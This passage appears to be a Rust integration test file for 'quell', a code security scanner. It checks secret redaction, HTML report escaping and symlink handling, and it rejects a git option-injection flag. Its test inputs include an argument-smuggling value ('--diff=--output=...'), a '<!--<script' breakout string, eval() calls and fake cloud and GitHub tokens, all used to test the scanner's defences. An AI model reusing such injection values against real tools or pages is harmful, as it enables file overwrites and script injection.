    let (code_base_pass, rep_base_pass) = run_quell_json(&dir, &["--baseline", &base_str]);
    assert_eq!(code_base_pass, 0, "matching baseline must pass: {rep_base_pass}");

    fs::write(dir.join("brand_new.ts"), "export function boom(z: string) { eval(z); }\n").unwrap();
    let (code_base_fail, rep_base_fail) = run_quell_json(&dir, &["--baseline", &base_str]);
    assert_eq!(code_base_fail, 1, "new issue beyond baseline must fail");
    assert_eq!(rep_base_fail["findings"].as_array().unwrap().len(), 1);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_clean_repo_passes_and_generates_html_and_sarif() {
    let dir = make_temp_dir("clean_reports");
    fs::write(
        dir.join("math.ts"),
        "export function sum(a: number, b: number): number {\n  return a + b;\n}\n",
    )
    .unwrap();

    let html_path = dir.join("out/index.html");
    let sarif_path = dir.join("out/report.sarif.json");

    let bin = env!("CARGO_BIN_EXE_quell");
    let out = Command::new(bin)
        .arg(&dir)
        .arg("--html")
        .arg(&html_path)
        .arg("--sarif")
        .arg(&sarif_path)
        .output()
        .expect("run quell");

    assert_eq!(out.status.code(), Some(0), "clean repo should pass with exit 0");
    let html = fs::read_to_string(&html_path).expect("HTML report written");
    assert!(html.contains("Gate Passed") || html.contains("__QUELL_REPORT_JSON__") == false);
    assert!(html.contains("\"grade\":\"A\""));

    let sarif_raw = fs::read_to_string(&sarif_path).expect("SARIF written");
    let sarif: Value = serde_json::from_str(&sarif_raw).expect("valid SARIF JSON");
    assert_eq!(sarif["version"], "2.1.0");
    assert_eq!(sarif["runs"][0]["results"].as_array().unwrap().len(), 0);

    let _ = fs::remove_dir_all(&dir);
}

fn quell_raw(args: &[&std::ffi::OsStr]) -> std::process::Output {
    Command::new(env!("CARGO_BIN_EXE_quell"))
        .args(args)
        .output()
        .expect("execute quell binary")
}

#[test]
fn test_secrets_never_leak_via_neighbour_context_or_shared_line() {
    let dir = make_temp_dir("redact");
    let aws1 = format!("AKIA{}", "IOSFODNN7QZXWVBM");
    let aws2 = format!("AKIA{}", "IOSFODNN7QZXWVBA");
    let gh = format!("ghp_{}", "Ab3dEf6hIj9lMn2pQr5tUv8xYz1BcDeFgHiJ");
    // eval() finding has raw neighbour lines in its context; line 4 holds two secrets
    let src = format!(
        "const x = 1;\neval(userInput);\nconst a = \"{aws1}\";\nconst b = \"{aws2}\" + \"{gh}\";\n"
    );
    fs::write(dir.join("a.ts"), &src).unwrap();
    // duplicated blocks embed raw source lines too
    let dup: String = (0..12).map(|i| format!("const v{i} = \"{aws1}\" + {i};\n")).collect();
    fs::write(dir.join("d1.ts"), &dup).unwrap();
    fs::write(dir.join("d2.ts"), &dup).unwrap();

    let out = quell_raw(&[dir.as_os_str(), "--json".as_ref(), "--no-html".as_ref()]);
    let stdout = String::from_utf8_lossy(&out.stdout);
    for secret in [&aws1, &aws2, &gh] {
        assert!(!stdout.contains(secret.as_str()), "raw secret {secret} leaked into report");
    }
    assert!(stdout.contains("\"JS001\""), "eval finding should still be reported");
}

#[test]
fn test_multibyte_secret_match_does_not_panic() {
    let dir = make_temp_dir("multibyte");
    fs::write(
        dir.join("b.ts"),
        "const u = \"postgres://user:Sup3rS3cretPw@db.exam.com/x€\";\n",
    )
    .unwrap();
    let (_, report) = run_quell_json(&dir, &[]);
    assert!(rule_ids(&report).contains(&"SEC009".to_string()));
}

#[test]
fn test_html_report_blocks_script_data_escape() {
    let dir = make_temp_dir("htmlxss");
    fs::write(dir.join("x.ts"), "eval(a); // <!--<script></script>\n").unwrap();
    let html_path = dir.join("out.html");
    quell_raw(&[
        dir.as_os_str(),
        "--html".as_ref(),
        html_path.as_os_str(),
        "--json".as_ref(),
    ]);
    let html = fs::read_to_string(&html_path).unwrap();
    assert!(!html.contains("<!--<script"), "raw `<!--<script` would break out of the data block");
    assert!(html.contains("\\u003c!--\\u003cscript"));
}

#[test]
fn test_invalid_custom_rule_and_diff_option_injection_are_rejected() {
    let dir = make_temp_dir("reject");
    fs::write(dir.join("a.ts"), "const a = 1;\n").unwrap();
    fs::write(
        dir.join("quell.json"),
        r#"{"custom_rules":[{"id":"X1","title":"t","pattern":"(unclosed"}]}"#,
    )
    .unwrap();
    let out = quell_raw(&[dir.as_os_str(), "--no-html".as_ref()]);
    assert_eq!(out.status.code(), Some(2), "bad custom regex must fail loudly");
    fs::remove_file(dir.join("quell.json")).unwrap();

    let pwned = dir.join("pwned");
    let flag = format!("--diff=--output={}", pwned.display());
    let out = quell_raw(&[dir.as_os_str(), "--no-html".as_ref(), flag.as_ref()]);
    assert_eq!(out.status.code(), Some(2));
    assert!(!dir.join("pwned...HEAD").exists() && !pwned.exists());
}

#[cfg(unix)]
#[test]
fn test_symlinks_are_not_followed_and_staged_works_from_subdir() {
    let dir = make_temp_dir("symlink");
    let outside = make_temp_dir("symlink_outside");
    fs::write(
        outside.join("secret.txt"),
        format!("const k = \"AKIA{}\";\n", "IOSFODNN7QZXWVBN"),
    )
    .unwrap();
    std::os::unix::fs::symlink(outside.join("secret.txt"), dir.join("leak.ts")).unwrap();
    fs::write(dir.join("ok.ts"), "const a = 1;\n").unwrap();
    let (_, report) = run_quell_json(&dir, &[]);
    assert!(
        report["findings"].as_array().unwrap().iter().all(|f| f["file"] != "leak.ts"),
        "symlink target outside the repo must not be scanned"
    );

    // --staged from a subdirectory must still see the staged file (previously: 0 files, gate PASS)
    let git = |args: &[&str]| {
        assert!(Command::new("git").args(args).current_dir(&dir).status().unwrap().success())
    };
    git(&["init", "-q"]);
    fs::create_dir_all(dir.join("sub")).unwrap();
    fs::write(dir.join("sub/s.ts"), "eval(foo);\n").unwrap();
    git(&["add", "sub/s.ts"]);
    let (code, report) = run_quell_json(&dir.join("sub"), &["--staged"]);
    assert_eq!(report["summary"]["files_scanned"], 1);
    assert!(rule_ids(&report).contains(&"JS001".to_string()));
    let _ = code;
}
